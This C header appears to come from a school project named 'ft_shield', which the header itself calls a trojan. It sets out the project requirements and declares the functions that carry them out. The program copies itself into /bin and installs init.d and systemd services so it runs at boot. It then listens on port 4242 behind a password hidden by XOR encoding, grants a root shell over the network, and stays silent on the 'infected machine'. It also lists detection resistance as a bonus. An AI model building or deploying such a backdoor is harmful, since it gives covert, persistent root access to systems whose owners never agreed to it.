/*
** ==========================================================================
** ft_shield.h - Main header for the ft_shield trojan project
** ==========================================================================
**
** PROJECT REQUIREMENTS (from subject):
**
** MANDATORY:
**  1. Binary launches only with root rights.
**  2. On launch, shows student login on stdout, then exits cleanly.
**  3. In the background, it copies itself to /bin/ft_shield (OS binaries).
**  4. The copy (/bin/ft_shield) must auto-start on boot (service/init).
**  5. The daemon runs as a background process.
**  6. Only ONE daemon instance can run at a time (PID lock).
**  7. Daemon listens on port 4242.
**  8. Supports up to 3 simultaneous client connections.
**  9. Password required on connect (NOT in clear in source code).
** 10. After auth, offers a command interface to launch a root shell.
** 11. The shell is accessed via a SEPARATE connection (not inline).
** 12. NO error messages on the infected machine — ever.
**
** BONUS:
**  - Useful extra commands (log user actions, quantify I/O data).
**  - Packing/optimisation to minimise binary size.
**  - Advanced disguise/detection resistance.
**
** ARCHITECTURE:
**   ./ft_shield (installer) → copies to /bin/ft_shield + creates service
**   /bin/ft_shield (daemon)  → daemonizes, listens on 4242
**   Client connects via nc   → Password → $> command prompt
**   $> shell                 → Next nc connection = root shell
*/

#ifndef FT_SHIELD_H
# define FT_SHIELD_H

/* ======================================================================= */
/*  STANDARD INCLUDES                                                       */
/* ======================================================================= */

# include <stdlib.h>      /* malloc, free, exit, getenv               */
# include <string.h>      /* memset, strcmp, strlen, strncpy               */
# include <unistd.h>      /* fork, execl, chdir, close, dup2, getuid, ... */
# include <sys/types.h>   /* pid_t, ssize_t, uid_t                        */
# include <sys/socket.h>  /* socket, bind, listen, accept, send, recv     */
# include <netinet/in.h>  /* struct sockaddr_in, htons, htonl             */
# include <signal.h>      /* sigaction, sigemptyset, kill                  */
# include <sys/wait.h>    /* waitpid, WNOHANG                             */
# include <fcntl.h>       /* open, O_RDONLY, O_WRONLY, O_CREAT, F_SETLK   */
# include <errno.h>       /* errno, EINTR, EAGAIN                         */
# include <pwd.h>         /* getpwuid, struct passwd                       */
# include <sys/stat.h>    /* chmod, mkdir, stat                            */
# include <sys/mman.h>    /* mmap, MAP_SHARED, MAP_ANONYMOUS              */
# include <limits.h>      /* PATH_MAX                                      */

/* ======================================================================= */
/*  CONSTANTS                                                               */
/* ======================================================================= */

/** Port the daemon listens on (required by subject) */
# define SHIELD_PORT        4242

/** Maximum concurrent clients (required: 3) */
# define MAX_CLIENTS        3

/** Generic buffer size for network I/O */
# define BUFFER_SIZE        4096

/** Maximum password input length */
# define PASSWORD_MAX_LEN   128

/** Installation path — "folder containing all OS binaries" */
# define INSTALL_PATH       "/bin/ft_shield"

/** SysV init script path — for boot persistence */
# define SERVICE_PATH       "/etc/init.d/ft_shield"

/** systemd unit file path — alternative boot persistence */
# define SYSTEMD_PATH       "/etc/systemd/system/ft_shield.service"

/** PID file path — for single-instance enforcement */
# define PID_FILE           "/var/run/ft_shield.pid"

/** Default shell executable for root shell */
# define DEFAULT_SHELL      "/bin/sh"

/*
** -----------------------------------------------------------------------
** PASSWORD ENCODING (XOR obfuscation)
** -----------------------------------------------------------------------
** The password is NEVER stored in clear text in the source or binary.
** Each byte of the password is XOR'd with a key at compile time.
** At runtime, the encoded bytes are decoded, compared, and wiped.
**
** Password : "4242"
** XOR Key  : 0x5A
**
** Encoding : '4' (0x34) ^ 0x5A = 0x6E
**            '2' (0x32) ^ 0x5A = 0x68
**            '4' (0x34) ^ 0x5A = 0x6E
**            '2' (0x32) ^ 0x5A = 0x68
**
** Running `strings ft_shield | grep 4242` returns NOTHING.
*/
# define XOR_KEY            0x5A
# define ENCODED_PASS_LEN   4

/* ======================================================================= */
/*  DATA STRUCTURES                                                         */
/* ======================================================================= */

/**
 * @struct s_shared_state
 * @brief Shared memory between parent daemon and forked children.
 *
 * Allocated with mmap(MAP_SHARED | MAP_ANONYMOUS) so that writes
 * from any child process are visible to the parent and vice-versa.
 *
 * shell_ready    : Set to 1 when a client types "shell".
 *                  The NEXT accepted connection will skip auth and
 *                  provide a direct root shell, then reset to 0.
 * active_clients : Current number of connected clients.
 *                  Incremented by parent on fork, decremented on reap.
 */
typedef struct s_shared_state
{
	int		shell_ready;
	int		active_clients;
}	t_shared_state;

/**
 * @struct s_daemon
 * @brief Global daemon state.
 *
 * listen_socket : The TCP socket fd bound to port 4242.
 * is_running    : Set to 0 to gracefully exit the accept loop.
 * pid_fd        : File descriptor of PID_FILE, kept open for flock.
 * daemon_pid    : PID of the final daemon process (after double-fork).
 * shared        : Pointer to mmap'd shared state (see above).
 */
typedef struct s_daemon
{
	int				listen_socket;
	int				is_running;
	int				pid_fd;
	pid_t			daemon_pid;
	t_shared_state	*shared;
}	t_daemon;

/* ======================================================================= */
/*  GLOBAL                                                                  */
/* ======================================================================= */

/** Global daemon state — accessible from signal handlers */
extern t_daemon	g_daemon;

/* ======================================================================= */
/*  FUNCTION DECLARATIONS — INSTALLER  (ft_shield_install.c)               */
/* ======================================================================= */

/**
 * ft_shield_install - Main installer entry point.
 *
 * Called when the binary is NOT at /bin/ft_shield:
 *  1. Print student login on stdout.
 *  2. Copy self to /bin/ft_shield.
 *  3. Create init.d + systemd service scripts.
 *  4. Enable service for boot persistence.
 *  5. Start the daemon by exec'ing /bin/ft_shield.
 *  6. Original process exits.
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_install(void);

/**
 * ft_shield_copy_self - Copy our binary to INSTALL_PATH (/bin/ft_shield).
 *
 * Reads from /proc/self/exe (link to our own executable) and writes
 * to INSTALL_PATH with mode 0755.
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_copy_self(void);

/**
 * ft_shield_create_service - Write SysV init script to SERVICE_PATH.
 *
 * Creates /etc/init.d/ft_shield with start/stop/status/restart commands.
 * This allows `service ft_shield start|stop|status` to work.
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_create_service(void);

/**
 * ft_shield_create_systemd_service - Write systemd unit to SYSTEMD_PATH.
 *
 * Creates /etc/systemd/system/ft_shield.service for systems using systemd.
 * Includes Type=forking and PIDFile directives.
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_create_systemd_service(void);

/**
 * ft_shield_enable_service - Register service for boot auto-start.
 *
 * Runs update-rc.d (SysV) and/or systemctl enable (systemd).
 * All output is silenced to /dev/null.
 *
 * Return: 0.
 */
int		ft_shield_enable_service(void);

/* ======================================================================= */
/*  FUNCTION DECLARATIONS — DAEMON CORE  (ft_shield_daemon.c)              */
/* ======================================================================= */

/**
 * ft_shield_daemon_start - Main daemon entry point.
 *
 * Called when our path is /bin/ft_shield:
 *  1. Daemonize (double-fork, setsid, chdir /, close fds).
 *  2. Acquire single-instance PID lock.
 *  3. Setup signal handlers.
 *  4. Init shared memory.
 *  5. Create TCP socket on port 4242.
 *  6. Enter accept loop (fork per client).
 *
 * Does not return.
 */
void	ft_shield_daemon_start(void);

/**
 * ft_shield_daemonize - Standard UNIX double-fork daemonization.
 *
 *  fork() → parent exits
 *  setsid()
 *  fork() → parent exits (prevent re-acquiring terminal)
 *  chdir("/")          — don't hold any mount
 *  close(0,1,2)        — detach from terminal
 *  open /dev/null → dup2 to 0,1,2
 *
 * Return: 0 in the final daemon child, -1 on error.
 */
int		ft_shield_daemonize(void);

/**
 * ft_shield_check_single_instance - Enforce one daemon instance.
 *
 * Opens PID_FILE, acquires an exclusive fcntl write-lock (LOCK_EX).
 * If another instance holds the lock, returns -1.
 * Otherwise writes our PID and keeps the fd open (lock persists).
 *
 * Return: fd on success (kept open), -1 if another instance running.
 */
int		ft_shield_check_single_instance(void);

/**
 * ft_shield_init_shared - Allocate shared memory for inter-process state.
 *
 * Uses mmap(MAP_SHARED | MAP_ANONYMOUS) so forked children share state.
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_init_shared(void);

/**
 * ft_shield_create_socket - Create, bind, listen on port 4242.
 *
 * Creates a TCP stream socket, sets SO_REUSEADDR, binds to INADDR_ANY:4242,
 * and calls listen() with a backlog of 5.
 *
 * Return: socket fd on success, -1 on error.
 */
int		ft_shield_create_socket(void);

/* ======================================================================= */
/*  FUNCTION DECLARATIONS — AUTHENTICATION  (ft_shield_auth.c)             */
/* ======================================================================= */

/**
 * ft_shield_authenticate - Interactive password authentication.
 *
 * Sends "Keycode: " prompt, receives input, verifies.
 * On wrong password, re-prompts indefinitely.
 * On success returns 1. On disconnect returns 0.
 *
 * @param client_fd  Client socket fd.
 * Return: 1 if authenticated, 0 if not.
 */
int		ft_shield_authenticate(int client_fd);

/**
 * ft_shield_verify_password - Compare input against XOR-decoded password.
 *
 * Decodes the stored encoded bytes at runtime, compares with input,
 * then wipes the decoded buffer from memory.
 *
 * @param input  Null-terminated user input (stripped of newline).
 * Return: 1 if match, 0 if mismatch.
 */
int		ft_shield_verify_password(const char *input);

/**
 * ft_shield_decode_password - XOR-decode the password into a buffer.
 *
 * @param out      Output buffer.
 * @param max_len  Size of output buffer.
 */
void	ft_shield_decode_password(char *out, int max_len);

/* ======================================================================= */
/*  FUNCTION DECLARATIONS — COMMAND INTERFACE  (ft_shield_shell.c)         */
/* ======================================================================= */

/**
 * ft_shield_command_loop - Interactive $> command prompt.
 *
 * After authentication, the client enters this loop.
 * Available commands:
 *   ?     / help  — show help text
 *   shell         — set shell_ready flag; next nc gets root shell
 *   quit  / exit  — disconnect
 *
 * Any other input is ignored with "Unknown command".
 *
 * @param client_fd  Client socket fd.
 */
void	ft_shield_command_loop(int client_fd);

/**
 * ft_shield_root_shell - Provide a direct root shell to the client.
 *
 * Called for connections when shared->shell_ready was set.
 * Redirects stdin/stdout/stderr to the client socket and
 * execl's DEFAULT_SHELL.  The subject requires root rights.
 *
 * @param client_fd  Client socket fd.
 */
void	ft_shield_root_shell(int client_fd);

/* ======================================================================= */
/*  FUNCTION DECLARATIONS — UTILITIES  (ft_shield_utils.c)                 */
/* ======================================================================= */

/**
 * ft_shield_signal_handler - Handle SIGTERM/SIGINT.
 *
 * Sets g_daemon.is_running = 0, triggering accept-loop exit.
 */
void	ft_shield_signal_handler(int sig);

/**
 * ft_shield_sigchld_handler - Handle SIGCHLD (empty, just interrupts accept).
 *
 * The actual reaping is done in the accept loop with waitpid(WNOHANG).
 * This handler exists solely to interrupt the blocking accept() call.
 */
void	ft_shield_sigchld_handler(int sig);

/**
 * ft_shield_setup_signals - Install all signal handlers.
 *
 * SIGTERM, SIGINT → graceful shutdown.
 * SIGCHLD         → interrupt accept for zombie reaping.
 * SIGPIPE         → ignored (prevent crash on broken client pipe).
 *
 * Return: 0 on success, -1 on error.
 */
int		ft_shield_setup_signals(void);

/**
 * ft_shield_cleanup - Free all daemon resources.
 *
 * Closes listen socket, PID fd, unmaps shared memory.
 * Removes PID_FILE.
 */
void	ft_shield_cleanup(void);

/**
 * ft_shield_silent_error - Placeholder for error logging.
 *
 * In production: does NOTHING (no output on infected machine).
 * For debugging: uncomment the body to log to a file.
 */
void	ft_shield_silent_error(const char *msg);

/**
 * ft_shield_get_username - Get calling user's login name.
 *
 * Uses getuid() + getpwuid() to retrieve the login.
 * Allocates and returns a copy (caller must free).
 *
 * Return: Allocated string, or NULL on error.
 */
char	*ft_shield_get_username(void);

/**
 * ft_shield_send - Send data to a socket with retry on EINTR.
 *
 * @param fd    Socket file descriptor.
 * @param data  Data buffer.
 * @param len   Bytes to send.
 * Return: total bytes sent, or -1 on error.
 */
int		ft_shield_send(int fd, const char *data, size_t len);

/**
 * ft_shield_recv - Receive data from a socket.
 *
 * @param fd    Socket file descriptor.
 * @param buf   Buffer to store data (will be null-terminated).
 * @param size  Buffer capacity.
 * Return: bytes received, 0 on disconnect, -1 on error.
 */
int		ft_shield_recv(int fd, char *buf, size_t size);

#endif /* FT_SHIELD_H */
